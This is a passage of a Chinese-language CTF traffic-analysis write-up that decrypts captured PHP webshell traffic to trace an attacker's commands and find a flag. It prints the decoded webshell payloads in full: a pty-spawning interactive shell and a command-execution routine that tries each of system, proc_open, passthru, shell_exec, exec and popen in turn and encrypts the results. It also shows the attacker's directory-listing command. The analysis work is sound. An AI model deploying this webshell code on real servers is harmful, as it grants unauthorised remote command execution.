            "file",
            $outputfile,
            "a"
        );
        $descriptorspec[2] = array(
            "file",
            $errorfile,
            "a"
        );
        $process = proc_open($bashPath, $descriptorspec, $pipes);
    }
    else
    {
        $env = array('TERM' => 'xterm');
        $process = proc_open($bashPath, $descriptorspec, $pipes,NULL,$env);
    }

    //$process = proc_open($bashPath, $descriptorspec, $pipes);

    if (! is_resource($process)) {
        exit(1);
    }

    stream_set_blocking($pipes[0], 0);

    if ($win) {
        $reader = fopen($outputfile, "r+");
        $error = fopen($errorfile, "r+");
    } else {
        stream_set_blocking($pipes[1], 0);
        stream_set_blocking($pipes[2], 0);
        $reader = $pipes[1];
        $error = $pipes[2];
    }

    @session_start();
    $_SESSION["run"] = true;
    session_write_close();

    finish();
    /*
    ob_end_clean();
    header("Connection: close");
    ignore_user_abort();
    ob_start();
    echo str_pad('',129);
    $size = ob_get_length();
    header("Content-Length: $size");
    ob_flush();
    ob_end_flush();
    flush();
    */
    //fastcgi_finish_request();
    if (! $win) {
        fwrite($pipes[0], sprintf("python -c 'import pty; pty.spawn(\"%s\")'\n", $bashPath));
        fflush($pipes[0]);
    }

    sleep(1);
    $idle=0;
    while ($_SESSION["run"] and $idle<1000000) {
        @session_start();
        @$writeBuffer = $_SESSION["writeBuffer"];
        session_write_close();
        if (strlen($writeBuffer) > 0) {
            fwrite($pipes[0], $writeBuffer);
            fflush($pipes[0]);

            session_start();
            $_SESSION["writeBuffer"] = "";
            session_write_close();
            $idle=0;
        }
        else
        {
         $idle=$idle+1;
        }
        while (($output = fread($reader, 10240)) != false) {
           /* if ($win)
            {
            fseek($reader, strlen($output));
            }*/
            if (!function_exists("mb_convert_encoding"))
                {
                   $output=getSafeStr($output);
                }
                else
                {
                    $output=mb_convert_encoding($output, 'UTF-8', mb_detect_encoding($output, "UTF-8,GBK"));
                }
            @session_start();
            $_SESSION["readBuffer"] = $_SESSION["readBuffer"] . $output;
            session_write_close();
        }
        if ($win)
            ftruncate($reader, 0);
        while (($errput = fread($error, 10240)) != false) {

            /*if ($win)
            {
             fseek($error, strlen($errput));
            }*/

            if (!function_exists("mb_convert_encoding"))
                {
                   $errput=getSafeStr($errput);
                }
                else
                {
                    $errput=mb_convert_encoding($errput, 'UTF-8', mb_detect_encoding($errput, "UTF-8,GBK"));
                }
            @session_start();
            $_SESSION["writeBuffer"]="";
            $_SESSION["readBuffer"] = $_SESSION["readBuffer"] . $errput;
            session_write_close();
        }
        if ($win)
            ftruncate($error, 0);
        sleep(0.8);
    }
    fclose($reader);
    fclose($error);
    unset($_SESSION["readBuffer"]);
    if ($win)
    {
        unlink($outputfile);
    unlink($errorfile);
    }

}
function finish()
{
    ob_end_clean();
    header("Connection: close");
    ignore_user_abort();
    ob_start();
    $size = ob_get_length();
    header("Content-Length: $size");
    ob_end_flush();
    flush();
}

function Encrypt($data)
{
 @session_start();
    $key = $_SESSION['k'];
    if(!extension_loaded('openssl'))
        {
            for($i=0;$i<strlen($data);$i++) {
                 $data[$i] = $data[$i]^$key[$i+1&15];
                }
            return $data;
        }
    else
        {
            return openssl_encrypt($data, "AES128", $key);
        }
}
$type="cmVhZA==";$type=base64_decode($type);$bashPath="";$bashPath=base64_decode($bashPath);$cmd="";$cmd=base64_decode($cmd);$whatever="bTh6RmliUjNKSmwwUHVCTDdkRjV4d1ZSNmNiUGIyMnpuU214OEpEb0g4dGk4TUdJQzNyS3ZieHlERlBHd2ZoSEVWZWkzZW5Oc0YxQkVXcUxNbnNOT2lDVHVldFM2ZHNUNnFWeXo4NzFtM1FCdFEyNEFzOHh4Wlp5R1hwVEUwbmhOMWZLMU05RzBWdnJRT3JmODhtR240b3hnSDZNTkl3WVdPclJBdjQ0Y1Z3QVRTOUY4SFc3OGpmdzRQQXNJM2drUlhHUU5CeWU2c3ZPemQwYXRnbnJIVnNRNVhXVW1KeTNacmNQTDVsTXdUeEMyYm9RUmJnd20yT20wMGJIUWh1NFVGdVNSM1hkaHBoM0pMZTYzSEIzZk82UmJ6amhMVk9qajdsRTBYTW5HZndEZTFiQThNSDVqMjBKa0ZQS2tyZElVQjNGeXFzZWJOYVRRcjNDWTh3aHFyTUVQSGRiSmRCdURMV2ZDWTJhZ1NkNEE0MnJlbTF6NE5tUWdJOUlacFRUd3l6Y2Nvc0g4TnU1bHVqUmRlR2dTREZxTDJBM2FnYnhKOTVlelBzOFdWSzZlUkRLbmp1eDdkMjUwZW51bHEzT0NxYTV4SVpWVVJCNjByWTlRQndFUzA3MGs0NEl3dndWSFRsaDFtZkZxUkI0VXdxWWpyZTIyVUQ1RWk2OHNGY2NHSHpDbGhVb09raWl5QVZmVnN4SWJBSXFrZVlEQWxDUkJJc3k3ZzB5dnJjZFNUb2xVWWRpY0JlN0ZaZ2JGOWw5Q2pJUnFqcnUxcGZmSHlHbzBleVpQVmszREtmRHhHUlNsOWd6MjByZ3hwQ3ZWSlRPajNUVVZTeXk5QXRJTUpvb0lXYjZMVmNpM1o5ZW9rejFzQXpQeHZ2eXpvME1kcENPMDVUa3FIZGljWXYzRGQ1ZVVjVmhTVEJNRzlBMHR2ME1aajV0T0tYUEU1dDk0azd0REZycDRhYXVZQ2hydkpqRVkzaHJCS2JibFZqazZNZkVZZzcxR05wYW5kbmZVb0RUTFlWWGwxa2dSdjRDQUpBV0R2MDgzU2xVZjNEUGlXdTdOaEpJRmpYZmFFVDJ6NUIzaXNOMUUyWXQwTEVzQlBLYWUzbHlmTDRFYXVDNlhlVVVaUEZSU1ZDa0dXSHdnZmk0MG9SNmxhdTBGTVpZR2toZGNJY3QwNENldEJBWXU3eFlKejl5TWszTmZQdE1IU0p3UFdHVFRhYVI1Y2Roa2gxeWI3WnhzUTN1b0lwakZJeFZJaGViZWRwUk1LM0d5dng2U0t6bU8wamlHZ1Q2YmdMdTkybk00dkZPSXEwbVo1akZ5bGlrZ1p2ZWZ6N1NXZ2ppWUN4ZENUMmpNaEMxYVZSRDNLWW1KZmsyNFdlNW9PeTN2QTJ2dEwzN29vRFRpbVladHJFSW41RThMd0w0M05Pdzh0TEs2OUpMcmR3UDVIZ0Rpc3g2OUVGSGJvRHNPejVoTDl0ZnVMR3RKdkprQldHaHFKQkRLNFpEczlzSHdlR0UyYlVkcjdBMXhYT0hITVdCa1BvQ2JGS0dMa01rRzI5QWQ=";$whatever=base64_decode($whatever);
main($type,$bashPath,$cmd,$whatever);
```

基本上都是在试探：

```bash
NZYfyl5iIdx9QBXWz4RznkFerVp25CsdBjfXXIgjiWP8YpkKgNQhlaVLXuz40Im0YeSo94a+uUMNhdOwXjV+Ui2GA1QesNWYsxShalfQYuZgMUPHjUnIWNRfc8zb29oHeJImj89DGkH/LhTc604LASUb/165JlZP7JGVcoIKBq/Y7Tnc5cxBx8pEOoQlaGU28NhzAsB8LCWU99jL8hLcOHkCSjeA5sXq1YcIkdAEMkfffTzSHz3SzLAd00MNfS7MgmEKPkb+NWOrnj4mB63SqX2gzk4pRplMFg76/KuwJW7id6JHWLFOJTXtt6HbdR7UBv1+SBDxxELPaNeoUnC0ULkIAcPUIU39ildwy9eL/N6n44eJJpTdqKmakUby7jhbyNoSh+ucK1v984c3uXAOrUeYBp55Kw25Q5VB38cufAWUlo1N3gG7FfVPvSxuPhRsA94TQ7GGT45JpV2AiFKfLQaf728woNOY9p2igdQJP0v/v0wu11tOnXtleJ9Xcaj+iHx8xNAGtU5F7LQtqTUtHu4BUhQ4TIUI2p1DvcoyjrAQ/WHlTAiSMVUBplZhCMJO1waHOtJvReScKxIpBM6SXptUqGNlOTYg2/omFQIbwgcC+oApSLSHuy44zClLWlEDbRfC0cApwI6t3ZHz7vK7jTWq33PlaLAxO3fDhiePb7kcGJjWj4UihzEPJH6D9P0cBln4QBmrBO+jQF7FDQ9LVfQ/FA/wQR674E9GHtOMNfTWE2DKeCVv5FHaecrEswF5oZvxHdVVFXU0H2AKDVbWYukoQv8VWPf3atj+NCDg3D8fYI8fhE0rnKMIhZDMjAJv1QQcAU5yPVvluca5Iw/BHLC2Sh5cy+j24hGGv4b1y13m2DWm2he3syls1xC7Z4HTq20yhBKvQ0szCyUqJmUr0WDctZjb/iUqu65LJKbOY+3xkBZLI2h8HJII8P+Ixmox0qi6ysySq5iuAC/Ie79tIA7oru4AKLXG0MSITy+V69A576vVTujeQCaDm4MBYPEmUTkn0MGsbfZA4jcrmlp945GXgOg5JLCSW6Fv2ZmguzGrKdOVtZ+Xmzv8DYbszJ/jcn3T4W6BLiRZDfWtEZdfNm3si8kmG3mQhInp4nNjB6SEkkLJ+s8qnI6Drxrf8mDB4McGDsKw4Tlodyxk3fGc+Jf9WYrIISyQhnjxZxkdGZxFsOmZK+K0XWlgC6pEMItEHxvQ4hOO8BzFtqM43UspK/UkRxTzQ9JqEAWC5muPbXy8bq1/+SwQtMyUraCHg4nukVLmDv2UzFnIlu+i4h48ftq3Lp5Fc+fzYcRf0ykSCY99LdaGCd/y2lXxCeiJyPQyQTay5JQC5nJRMUrxm3g3s/gOLbc5G/12q1hQeSLfIa5U3DatY/YAovdYH2qCWStOJwJoaarvKANFLgEVVqGmENM0mVPkcoNuxHDETsEbYFTdSmPywJzbyZYXADTF1+ir3AaYajsSdfEGE27qD4gJK850f1E64JnrVcfz2TVHEkNCoG9f1RvZdggceQAi1+MuKcmllBY0jIQYDTUqvjbPqnLxQq/OMw2N1XRE36bTOg4DJIKraaXiqeRaq2KbzYE1O7FsWeW9bliVPsILcdQKh8dKGAvHfkVBCPrG2/ZQvT2/jmtf4RV6TBVmrS9YkhdGLnp96QvMwr0CO40zUnQB/NRrV8L2pEaKBpUZTiF37lVhOAJ0Rw4aCidITqYyMi4FMr6eHpHuFJtHYQ94LnY0s//QgYgJ6hZ1dQ90brO6wc8GLusVfrjDW4HbdY3y27gYHSf0aKtJWsh0PR1WfrKAtg+aj+VscPfy6HIgWivYZ+cxJ6rxc2lg9t2FydxfNHb26DR0LZ+y3ZmECVI0GHAUTH7Y0FHrPez4+IOxadtK9zHlOBn0oIyslh0CFlPwVMW+zum2h33ZrLbabdg6+uOBzD6IBPO49pX+1WcKTwwvb7hzZ24eJMtUvjoabjepaMaA3cLCroveaSqQSGX78LBY6C8+4WyRsfzKVc5vdC9hSj0X5NC0VoJxjj6eyywMSuJMQsy76U60AjgGlaweb/7XWROxsGyQwBDBuwQ7XY03yGCR0G2VVXUMHCkLLT/Zt59JUsQw+BGlomYwCtY1EjotbFINFIgsiznHG2uMMCzcOlYWaqhQC7desiTdx4Sw5iNsmP6jx/JtTMEsVXzkDJZJqC6ng4HpwyV4bHNHSqmSbwM5j9iGliyIF5rNMuBl87tX0lHqnY2AHrECBfFImoCIfVspopkhmwDCtgSZbDn5Z4buaZff8DdoAvchkZk9slt5iv/UKDB7f0dFm1N8x5cMxhKO+/u475eAxY+ZkgJiJUsILn0jk8OVOTTUR+7RCATh+9orNjV4ZpP9GsLctCPlD9tGCfk6hUkxHBQZdwQElnoXclrpJEPlfmq1JHowgi4oJZlHfucxw5/d84v8hxMdj9J8Ln4mVuU83eqGe7eHYYQRTCEop5XD7p/L9+08MHuD5loveuXCc35ZSa11JXjt5P+Rkb6hg8bUck80vcngMti251QBJYZArOJxfaSzYY3prjzfC6TTnehEReRfHpubwuPXNiMpu+Wtcr8KnGEy88GjTpLKC9ul2rhAzICa7AjF8sSTEy1mHlfRpzFHf2aJnZQZRXyS0dBMOsxQk79OzB53i6FYu8D8QjHv0JV5tioSQymuUHXD77y0Bgm/W1AcA9qEQNpC28BvO+JZTfjxhkxGVARWV7UBG0unh9CtaDwMjdVTiPOVr/ypshAQoTu6kqsNSATQFfcrR2E3O9uwTygzMKFuK2Cd2tyJpdT+n2sczCA1MCsw0Dskv+eOdNH+g+j2iyK7XXhcNuovqXqiMKyEreIpOgI6O9TyO7rr6Y6rpXhU/EN4d4FDh0EH3bVZM9PNRoPaO/C7O375njFlQqSSuE+f9UOtNa73Gp9LoP8LOdqPJRTlXtoe8fXWanWgsZ+IOmJSchi50T3G890/mqYVudM9Ta1CnzluChie8jj+NinDC7BDL0y7b7JHH2GO4eCAILMQo6/mtv0uM2DTlB1P8NHCRd51zLsqa5V9saGTqNMQw6LDC8bC8k4t5HXp+y4poU16tVvIUTG8QMRJqQt/IMtmyNSUKPTOb25wMwIvlZIoZw/jNTVSHwudJNn9qd9j7AkM0pfx29S0ZVS3zz4/ZYnXBKhS8+LCYz1sKwxl7Yimv0B3nq8g7fCzM9Xxes65s/WKvEnhrgepJDKKjSlI8mBnE9wG60EuKmp3fKtRw6VmnkRNUySHCUAMNeYBTFHmxn4RmUmk/DPuM2EbiOwSCokgx13+ZBdJd+tar0Qb9ypZoc1qWt9L5XB6+oFt2D213hm442mT34gphJjsWHafss+FCzPAh4Nndb86emrer4pyWyIowxKqxura3JjmzNZv2oeyScWUfktLrz3K6/I6aD8TuJs/ZsmxnLbEZ7bkz5lv2fbnGltQQbQ0NUE5fpOsjCVjA49N926nY91KyIMzp3g6ptHBnv4lV3B+HdnqIKQuE/TIfN6PYhkY+fAh21ERvcUEiqucheR7oPDCG/+0ykO4DNGh5BpqJgd7eYvm3BVRnK+/LFTgYAmjlCch+8OyASR2S+ihiCVuqjdTUGQoTboB2/FhiJ0Yax8U3dKNwan0tn7G5p5uxnN8NOQbYSNnsGvkdrpoAXh4T/JdVvajjvwjwo8QjDcSGUfRNZoUiML98zyTleBq8aVGxl8/wAdV4aa/0qKOPop2T/wsaUtgAEll75Tb9pUzsMD+v5kOTlRh1a1xWuMBMaXt6Zsn/j67xwvKmMncKxbiNlFQp+sa9jUndil4dvCJBY2qlBB2xy6j4Xw8Gyqu1uJE8Za+CHi/DKNTQZIfM/o9l5oqORayF6bMUVANpRkJ1Q0LOYyBGKdSCCQkHz9EsolE9Lste2io5dq0OtGi874pKsAXZ9LXIU7SNZSnvnoFCJPifwIkMJnfTMu/nuBdMsUujttHjUHj3xVr4+ED1Tq/51XxShaTdevooRs5lEKvFt8Q3R/M8R7l9Tcs62JC6X2wFg6p+3qxCFtngitUK/N7EfU8XmdrlgNrLTjKVkl4crGvTQRKW/nAda7KPrzviQ6oztkz1DJ5OjeCF5oU99LZ3D7QOzEP2TTr5nxTG/pgDDX2Vns7JZrHDvu82fqMZ8IU5Na677UnZIegYRfcaZdpV6RLDewtwlre1JrpD1otXb+q+9lsVEdaEUw1eOUqQeG+KgApGVZd+xh2GbI1Xv0ekwNZiYw/PjumIRcKOOSi4bAqzbOUdxzu+yEDeDGlP7URqpKQik914PKSYOM0HSrLsDv7s8LjFLsb9gpxPybC/ydYjaXYbRxdgA8IEkURud+WE2i5r3o2pvyWQ2yflxa3CTAArjbb4bYleB/lpWbhkzBDL+4yAbqP6lD4ka93TbkFRVXyA7h61hapRKtJw4WYYEh+xR7jElaXkwO5bQ/dCSdi0fIKCU6krApDRKHJAvTvG88HF4U/pcvL2t+yMc+98gpUUzym6jBixRU1z/PkmhzkoB9kP9XZTRvB75bGQlsFl4gsFmYY+j+qB5A6Glamr3vCEqXdUl+uFmzy+5M5tB1MWzroEVseTkA/0r7U8icrvDPavEOt/hL6GxrEaSt7aW36mjlb2wJLjKbT6DWaLVxJPUGAMCQpPSQ2eZ30QmwneNwPhY2vaq/uhutXQd31OwtrajpPmtZfXzyqk4+6y2GLcGvVGO8LbaXjRn9qS/Mcl1zeBNGj5VhnQ+uatQa5AYf2nXM77/hqHrDALlqvRul3Q2+KO0a+EjTdBC3D5USKcM0Usujg1DjubREbv4ACdwKs+WKvsxaXPx2+kIG/L1bB+UaUeBRA2aodvBESJ9ltH/iB5A1oLLNud5VNqbnriR6s20kjNs3AhvoJO8T85Ro2YFmYMuE9Ikb5LYeBiqr8Hp62ZLUZ2J9nOkeToz43BwHH3BM5SqiA+h1o56fvACpSLai5viWUECmEorz0zQNJO2odnYFkGfayzPpGScAHBJfz5OhBZZ7rOdpKQG7SMm3IhQmSbJjGDKBk0p9whY9WfQYLECdC7/z6G0XBSeo2x9bBVbhvcYNFj3qGW5FgSoSiqIqU6iZek3XcwwGuoLLgExa5OtmiDeFP2TkgK7LvG8f0Z04/iOdvJSRvXllidhKXdIpYwWv8F4p3is5pR+wLVWKGvbsfd+ajrAciesX2p9GAEiZVnzrncCvJ3Z8jYZyRlfanBRMyJvHFeD8DkMlVvCUC5RRuf4niF61986PvQSvKbM6IeWU7OhkEi+JwddeEwfBPC4+DbPQ/UnHaP/kPzgIV8PKLLJVKfiWlfl1mWcu7wDg6nEZz0eXfxrgtMoKb0HBBE5QKr+T9aRe6KfL1J4uVGlaaPaa8ee+ZqCZ1vVXAL31pkuqXR5dmsRwA1iwpDbwR/KOVbxbww9kdnQUaeZyB2cxsZurW4FFF4XPCL93v2jhKSNlgCRklROOwbDjzhJJ/AQIKI+YHCi+JGq5XlMwO40yUu5PtP2RzvLfhbdn/0uqBwx7UUhmcbLOjy2bRLjBAXfwmEuMIGmYry6nE6aPvbZ5gwo2w9IRgV/iCQGQ/NgTeyDmultbWp/EKxzJppYC80QaXYoc9nHDk3m2hqncJ014sCNCFfbQ36rtwaAOl+PQy9DSzhIhORT+LLvgAWSKmTq26EcWKaG2MG1DSxcYmlw==
```

解密：

```bash
assert|eval(base64_decode('QGVycm9yX3JlcG9ydGluZygwKTsNCg0KZnVuY3Rpb24gZ2V0U2FmZVN0cigkc3RyKXsNCiAgICAkczEgPSBpY29udigndXRmLTgnLCdnYmsvL0lHTk9SRScsJHN0cik7DQogICAgJHMwID0gaWNvbnYoJ2diaycsJ3V0Zi04Ly9JR05PUkUnLCRzMSk7DQogICAgaWYoJHMwID09ICRzdHIpew0KICAgICAgICByZXR1cm4gJHMwOw0KICAgIH1lbHNlew0KICAgICAgICByZXR1cm4gaWNvbnYoJ2diaycsJ3V0Zi04Ly9JR05PUkUnLCRzdHIpOw0KICAgIH0NCn0NCmZ1bmN0aW9uIG1haW4oJGNtZCwkcGF0aCkNCnsNCiAgICBAc2V0X3RpbWVfbGltaXQoMCk7DQogICAgQGlnbm9yZV91c2VyX2Fib3J0KDEpOw0KICAgIEBpbmlfc2V0KCdtYXhfZXhlY3V0aW9uX3RpbWUnLCAwKTsNCiAgICAkcmVzdWx0ID0gYXJyYXkoKTsNCiAgICAkUGFkdEpuID0gQGluaV9nZXQoJ2Rpc2FibGVfZnVuY3Rpb25zJyk7DQogICAgaWYgKCEgZW1wdHkoJFBhZHRKbikpIHsNCiAgICAgICAgJFBhZHRKbiA9IHByZWdfcmVwbGFjZSgnL1ssIF0rLycsICcsJywgJFBhZHRKbik7DQogICAgICAgICRQYWR0Sm4gPSBleHBsb2RlKCcsJywgJFBhZHRKbik7DQogICAgICAgICRQYWR0Sm4gPSBhcnJheV9tYXAoJ3RyaW0nLCAkUGFkdEpuKTsNCiAgICB9IGVsc2Ugew0KICAgICAgICAkUGFkdEpuID0gYXJyYXkoKTsNCiAgICB9DQogICAgJGMgPSAkY21kOw0KICAgIGlmIChGQUxTRSAhPT0gc3RycG9zKHN0cnRvbG93ZXIoUEhQX09TKSwgJ3dpbicpKSB7DQogICAgICAgICRjID0gJGMgLiAiIDI+JjFcbiI7DQogICAgfQ0KICAgICRKdWVRREJIID0gJ2lzX2NhbGxhYmxlJzsNCiAgICAkQnZjZSA9ICdpbl9hcnJheSc7DQogICAgaWYgKCRKdWVRREJIKCdzeXN0ZW0nKSBhbmQgISAkQnZjZSgnc3lzdGVtJywgJFBhZHRKbikpIHsNCiAgICAgICAgb2Jfc3RhcnQoKTsNCiAgICAgICAgc3lzdGVtKCRjKTsNCiAgICAgICAgJGtXSlcgPSBvYl9nZXRfY29udGVudHMoKTsNCiAgICAgICAgb2JfZW5kX2NsZWFuKCk7DQogICAgfSBlbHNlIGlmICgkSnVlUURCSCgncHJvY19vcGVuJykgYW5kICEgJEJ2Y2UoJ3Byb2Nfb3BlbicsICRQYWR0Sm4pKSB7DQogICAgICAgICRoYW5kbGUgPSBwcm9jX29wZW4oJGMsIGFycmF5KA0KICAgICAgICAgICAgYXJyYXkoDQogICAgICAgICAgICAgICAgJ3BpcGUnLA0KICAgICAgICAgICAgICAgICdyJw0KICAgICAgICAgICAgKSwNCiAgICAgICAgICAgIGFycmF5KA0KICAgICAgICAgICAgICAgICdwaXBlJywNCiAgICAgICAgICAgICAgICAndycNCiAgICAgICAgICAgICksDQogICAgICAgICAgICBhcnJheSgNCiAgICAgICAgICAgICAgICAncGlwZScsDQogICAgICAgICAgICAgICAgJ3cnDQogICAgICAgICAgICApDQogICAgICAgICksICRwaXBlcyk7DQogICAgICAgICRrV0pXID0gTlVMTDsNCiAgICAgICAgd2hpbGUgKCEgZmVvZigkcGlwZXNbMV0pKSB7DQogICAgICAgICAgICAka1dKVyAuPSBmcmVhZCgkcGlwZXNbMV0sIDEwMjQpOw0KICAgICAgICB9DQogICAgICAgIEBwcm9jX2Nsb3NlKCRoYW5kbGUpOw0KICAgIH0gZWxzZSBpZiAoJEp1ZVFEQkgoJ3Bhc3N0aHJ1JykgYW5kICEgJEJ2Y2UoJ3Bhc3N0aHJ1JywgJFBhZHRKbikpIHsNCiAgICAgICAgb2Jfc3RhcnQoKTsNCiAgICAgICAgcGFzc3RocnUoJGMpOw0KICAgICAgICAka1dKVyA9IG9iX2dldF9jb250ZW50cygpOw0KICAgICAgICBvYl9lbmRfY2xlYW4oKTsNCiAgICB9IGVsc2UgaWYgKCRKdWVRREJIKCdzaGVsbF9leGVjJykgYW5kICEgJEJ2Y2UoJ3NoZWxsX2V4ZWMnLCAkUGFkdEpuKSkgew0KICAgICAgICAka1dKVyA9IHNoZWxsX2V4ZWMoJGMpOw0KICAgIH0gZWxzZSBpZiAoJEp1ZVFEQkgoJ2V4ZWMnKSBhbmQgISAkQnZjZSgnZXhlYycsICRQYWR0Sm4pKSB7DQogICAgICAgICRrV0pXID0gYXJyYXkoKTsNCiAgICAgICAgZXhlYygkYywgJGtXSlcpOw0KICAgICAgICAka1dKVyA9IGpvaW4oY2hyKDEwKSwgJGtXSlcpIC4gY2hyKDEwKTsNCiAgICB9IGVsc2UgaWYgKCRKdWVRREJIKCdleGVjJykgYW5kICEgJEJ2Y2UoJ3BvcGVuJywgJFBhZHRKbikpIHsNCiAgICAgICAgJGZwID0gcG9wZW4oJGMsICdyJyk7DQogICAgICAgICRrV0pXID0gTlVMTDsNCiAgICAgICAgaWYgKGlzX3Jlc291cmNlKCRmcCkpIHsNCiAgICAgICAgICAgIHdoaWxlICghIGZlb2YoJGZwKSkgew0KICAgICAgICAgICAgICAgICRrV0pXIC49IGZyZWFkKCRmcCwgMTAyNCk7DQogICAgICAgICAgICB9DQogICAgICAgIH0NCiAgICAgICAgQHBjbG9zZSgkZnApOw0KICAgIH0gZWxzZSB7DQogICAgICAgICRrV0pXID0gMDsNCiAgICAgICAgJHJlc3VsdFsic3RhdHVzIl0gPSBiYXNlNjRfZW5jb2RlKCJmYWlsIik7DQogICAgICAgICRyZXN1bHRbIm1zZyJdID0gYmFzZTY0X2VuY29kZSgibm9uZSBvZiBwcm9jX29wZW4vcGFzc3RocnUvc2hlbGxfZXhlYy9leGVjL2V4ZWMgaXMgYXZhaWxhYmxlIik7DQogICAgICAgICRrZXkgPSAkX1NFU1NJT05bJ2snXTsNCiAgICAgICAgZWNobyBlbmNyeXB0KGpzb25fZW5jb2RlKCRyZXN1bHQpKTsNCiAgICAgICAgcmV0dXJuOw0KICAgICAgICANCiAgICB9DQogICAgJHJlc3VsdFsic3RhdHVzIl0gPSBiYXNlNjRfZW5jb2RlKCJzdWNjZXNzIik7DQogICAgJHJlc3VsdFsibXNnIl0gPSBiYXNlNjRfZW5jb2RlKGdldFNhZmVTdHIoJGtXSlcpKTsNCiAgICBlY2hvIGVuY3J5cHQoanNvbl9lbmNvZGUoJHJlc3VsdCkpOw0KfQ0KDQoKZnVuY3Rpb24gRW5jcnlwdCgkZGF0YSkKewogQHNlc3Npb25fc3RhcnQoKTsKICAgICRrZXkgPSAkX1NFU1NJT05bJ2snXTsKCWlmKCFleHRlbnNpb25fbG9hZGVkKCdvcGVuc3NsJykpCiAgICAJewogICAgCQlmb3IoJGk9MDskaTxzdHJsZW4oJGRhdGEpOyRpKyspIHsKICAgIAkJCSAkZGF0YVskaV0gPSAkZGF0YVskaV1eJGtleVskaSsxJjE1XTsKICAgIAkJCX0KCQkJcmV0dXJuICRkYXRhOwogICAgCX0KICAgIGVsc2UKICAgIAl7CiAgICAJCXJldHVybiBvcGVuc3NsX2VuY3J5cHQoJGRhdGEsICJBRVMxMjgiLCAka2V5KTsKICAgIAl9Cn0KJGNtZD0iWTJRZ0wzWmhjaTkzZDNjdmFIUnRiQzkxY0d4dllXUXZJRHRzY3c9PSI7JGNtZD1iYXNlNjRfZGVjb2RlKCRjbWQpOyRwYXRoPSJMM1poY2k5M2QzY3ZhSFJ0YkM5MWNHeHZZV1F2IjskcGF0aD1iYXNlNjRfZGVjb2RlKCRwYXRoKTsNCm1haW4oJGNtZCwkcGF0aCk7'));
```

解密：

```bash
@error_reporting(0);

function getSafeStr($str){
    $s1 = iconv('utf-8','gbk//IGNORE',$str);
    $s0 = iconv('gbk','utf-8//IGNORE',$s1);
    if($s0 == $str){
        return $s0;
    }else{
        return iconv('gbk','utf-8//IGNORE',$str);
    }
}
function main($cmd,$path)
{
    @set_time_limit(0);
    @ignore_user_abort(1);
    @ini_set('max_execution_time', 0);
    $result = array();
    $PadtJn = @ini_get('disable_functions');
    if (! empty($PadtJn)) {
        $PadtJn = preg_replace('/[, ]+/', ',', $PadtJn);
        $PadtJn = explode(',', $PadtJn);
        $PadtJn = array_map('trim', $PadtJn);
    } else {
        $PadtJn = array();
    }
    $c = $cmd;
    if (FALSE !== strpos(strtolower(PHP_OS), 'win')) {
        $c = $c . " 2>&1\n";
    }
    $JueQDBH = 'is_callable';
    $Bvce = 'in_array';
    if ($JueQDBH('system') and ! $Bvce('system', $PadtJn)) {
        ob_start();
        system($c);
        $kWJW = ob_get_contents();
        ob_end_clean();
    } else if ($JueQDBH('proc_open') and ! $Bvce('proc_open', $PadtJn)) {
        $handle = proc_open($c, array(
            array(
                'pipe',
                'r'
            ),
            array(
                'pipe',
                'w'
            ),
            array(
                'pipe',
                'w'
            )
        ), $pipes);
        $kWJW = NULL;
        while (! feof($pipes[1])) {
            $kWJW .= fread($pipes[1], 1024);
        }
        @proc_close($handle);
    } else if ($JueQDBH('passthru') and ! $Bvce('passthru', $PadtJn)) {
        ob_start();
        passthru($c);
        $kWJW = ob_get_contents();
        ob_end_clean();
    } else if ($JueQDBH('shell_exec') and ! $Bvce('shell_exec', $PadtJn)) {
        $kWJW = shell_exec($c);
    } else if ($JueQDBH('exec') and ! $Bvce('exec', $PadtJn)) {
        $kWJW = array();
        exec($c, $kWJW);
        $kWJW = join(chr(10), $kWJW) . chr(10);
    } else if ($JueQDBH('exec') and ! $Bvce('popen', $PadtJn)) {
        $fp = popen($c, 'r');
        $kWJW = NULL;
        if (is_resource($fp)) {
            while (! feof($fp)) {
                $kWJW .= fread($fp, 1024);
            }
        }
        @pclose($fp);
    } else {
        $kWJW = 0;
        $result["status"] = base64_encode("fail");
        $result["msg"] = base64_encode("none of proc_open/passthru/shell_exec/exec/exec is available");
        $key = $_SESSION['k'];
        echo encrypt(json_encode($result));
        return;

    }
    $result["status"] = base64_encode("success");
    $result["msg"] = base64_encode(getSafeStr($kWJW));
    echo encrypt(json_encode($result));
}

function Encrypt($data)
{
 @session_start();
    $key = $_SESSION['k'];
    if(!extension_loaded('openssl'))
        {
            for($i=0;$i<strlen($data);$i++) {
                 $data[$i] = $data[$i]^$key[$i+1&15];
                }
            return $data;
        }
    else
        {
            return openssl_encrypt($data, "AES128", $key);
        }
}
$cmd="Y2QgL3Zhci93d3cvaHRtbC91cGxvYWQvIDtscw==";$cmd=base64_decode($cmd);$path="L3Zhci93d3cvaHRtbC91cGxvYWQv";$path=base64_decode($path);
main($cmd,$path);
```

露出鸡脚了：

```bash
cd /var/www/html/upload/ ;ls
/var/www/html/upload/
```

追踪eq13服务端的回显：

```bash
{"status":"c3VjY2Vzcw==","msg":".....太长了，解密出来不是有效信息"}
```

过，然后继续解密服务端的回显:

```bash
xbTMjEWJ4I0Nhpo9R9LHDDjwL/tR0tlHrKEzyAuHzv/hxozMFttIco2s2OmFgA4GgkDkfhr5qYO1s2h7AfsFauzbtvap8rna9d8dDrdlPIiC1bO4VHI8LQTx82v36JFmZN0D2D5IFiG/krBiRdP2Jw==
```

解密：

```bash
{"status":"c3VjY2Vzcw==","msg":"MTc3NDIzNDg1OS5kY2ljLnBocAoxNzc0MjM1ODU5LmRjaWMucGhwCmZmZmZmZjExMWFHCg=="}
```

```bash
success

1774234859.dcic.php
1774235859.dcic.php
ffffff111aG
```

从这里已经知道，攻击者在试探，最后在最后一条POST 找到flag,追踪一下，解密这个流的加密信息:

![image-20260412162342870](./images/06.webp)

解密:

```bash
@error_reporting(0);

function getSafeStr($str){
    $s1 = iconv('utf-8','gbk//IGNORE',$str);
    $s0 = iconv('gbk','utf-8//IGNORE',$s1);
    if($s0 == $str){
        return $s0;
    }else{
        return iconv('gbk','utf-8//IGNORE',$str);
    }
}
function main($cmd,$path)
{
    @set_time_limit(0);
    @ignore_user_abort(1);
    @ini_set('max_execution_time', 0);
    $result = array();
    $PadtJn = @ini_get('disable_functions');
    if (! empty($PadtJn)) {
        $PadtJn = preg_replace('/[, ]+/', ',', $PadtJn);
        $PadtJn = explode(',', $PadtJn);
        $PadtJn = array_map('trim', $PadtJn);
    } else {
        $PadtJn = array();
    }
    $c = $cmd;
    if (FALSE !== strpos(strtolower(PHP_OS), 'win')) {
        $c = $c . " 2>&1\n";
    }
    $JueQDBH = 'is_callable';
    $Bvce = 'in_array';
